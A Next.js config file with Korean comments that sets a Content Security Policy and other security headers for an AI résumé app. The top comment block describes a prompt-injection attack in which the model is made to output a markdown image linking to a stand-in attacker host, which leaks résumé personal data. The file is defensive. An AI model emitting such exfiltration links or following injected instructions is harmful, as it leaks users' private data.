import type { NextConfig } from "next";

/**
 * 보안 헤더
 * ------------------------------------------------------------------
 * 특히 CSP는 이 앱에서 **실제 공격 경로 하나를 직접 막습니다.**
 *
 * 어시스턴트 응답은 마크다운으로 렌더링됩니다. 프롬프트 인젝션에 성공한
 * 공격자가 `![](https://공격자/?d=<이력서PII>)` 한 줄만 출력하게 만들면
 * 브라우저가 **클릭 없이** 그 URL을 요청합니다(React는 preload까지 붙입니다).
 * `img-src`가 이 요청을 차단합니다. (1차 방어는 MessageBubble에서 img를
 * 아예 렌더링하지 않는 것이고, 이건 2차 방어입니다.)
 *
 * `connect-src 'self'`는 같은 이유로 fetch/XHR 유출 경로를 막습니다.
 * pdfjs를 로컬 번들로 옮긴 덕분에 외부 출처를 하나도 허용하지 않아도 됩니다.
 *
 * `'unsafe-inline'`이 script-src에 남아 있는 이유: Next의 하이드레이션
 * 부트스트랩이 인라인 스크립트를 씁니다. 없애려면 nonce를 발급하는 미들웨어가
 * 필요합니다. 다만 이 앱에는 확인된 XSS 경로가 없습니다 —
 * react-markdown은 rehype-raw 없이 원시 HTML을 이스케이프하고,
 * 인쇄용 HTML은 모든 사용자 입력을 escape합니다.
 */
/**
 * Cloudflare Web Analytics 비콘.
 *
 * Cloudflare가 **엣지에서** 이 스크립트를 페이지에 주입하기 때문에, 우리 코드에는
 * 흔적이 없는데도 CSP에 걸립니다. 로컬 workerd에서는 주입이 없어 재현되지 않고,
 * **실제 배포된 사이트를 브라우저로 열어야** 드러납니다.
 * (허용하지 않으면 앱은 정상 동작하지만 분석 데이터가 조용히 사라집니다.)
 */
const CF_ANALYTICS = 'https://static.cloudflareinsights.com';

const CSP = [
  "default-src 'self'",
  `script-src 'self' 'unsafe-inline' ${CF_ANALYTICS}`,
  "style-src 'self' 'unsafe-inline'",
  // 이미지 유출 채널 차단 — 원격 출처를 일절 허용하지 않습니다.
  "img-src 'self' data: blob:",
  // next/font가 폰트를 빌드 타임에 self-host하므로 외부 출처가 필요 없습니다.
  "font-src 'self' data:",
  // API는 same-origin, 그리고 분석 비콘의 전송 대상만 허용합니다.
  `connect-src 'self' ${CF_ANALYTICS} https://cloudflareinsights.com`,
  // pdfjs 워커
  "worker-src 'self' blob:",
  // 이력서 인쇄용 srcdoc iframe
  "frame-src 'self'",
  "object-src 'none'",
  "base-uri 'self'",
  /* 폼을 보내는 곳은 이 앱과 Overleaf 한 곳뿐입니다. "Overleaf 에서 열기" 가 이력서의 LaTeX 소스를
   * 새 탭의 Overleaf 로 POST 합니다(`lib/resume/render/overleaf.ts`, 사용자가 누른 단추에서만).
   * 받는 쪽이 사용자 자신의 Overleaf 계정이라 공격자가 고를 수 있는 유출처가 아닙니다. */
  "form-action 'self' https://www.overleaf.com",
  "frame-ancestors 'none'",
].join('; ');

const SECURITY_HEADERS = [
  { key: 'Content-Security-Policy', value: CSP },
  { key: 'X-Content-Type-Options', value: 'nosniff' },
  { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
  { key: 'X-Frame-Options', value: 'DENY' },
  /* HSTS. Cloudflare는 커스텀 도메인에 이걸 자동으로 붙이지 않습니다. 없으면 최초
   * 방문(또는 만료 후) http:// 접속이 적대적 네트워크에서 다운그레이드될 수 있고,
   * 이 앱은 페이지에 이력서 PII를 붙여넣으므로 세션 스트리핑 = 전면 PII 가로채기입니다. */
  { key: 'Strict-Transport-Security', value: 'max-age=63072000; includeSubDomains' },
  /* window.opener를 끊어 탭내빙·XS-Leaks 표면을 줄입니다 (이 앱은 팝업/OAuth 없음). */
  { key: 'Cross-Origin-Opener-Policy', value: 'same-origin' },
  {
    key: 'Permissions-Policy',
    // interest-cohort(FLoC)는 폐기됐지만 구형 대비 남기고, 후속인 browsing-topics도 함께 opt-out.
    value: 'camera=(), microphone=(), geolocation=(), interest-cohort=(), browsing-topics=()',
  },
];

const nextConfig: NextConfig = {
  reactCompiler: true,
  // x-powered-by: Next.js 를 내보내지 않습니다(버전 탐색 단서를 줄임).
  poweredByHeader: false,
  /* `serverExternalPackages: ["pdfjs-dist"]`를 제거했습니다.
   * pdfjs를 CDN에서 받던 시절, 서버 번들이 canvas를 참조해 깨지는 것을 막는
   * 설정이었습니다. 지금은 클라이언트에서만 동적 import하므로 서버 번들에
   * 아예 등장하지 않고, 오히려 이 설정이 워커 파일(pdf.worker.min.mjs) 번들링과
   * 충돌해 "Package pdfjs-dist can't be external" 경고를 냈습니다. */
  async headers() {
    return [{ source: '/:path*', headers: SECURITY_HEADERS }];
  },
};

export default nextConfig;
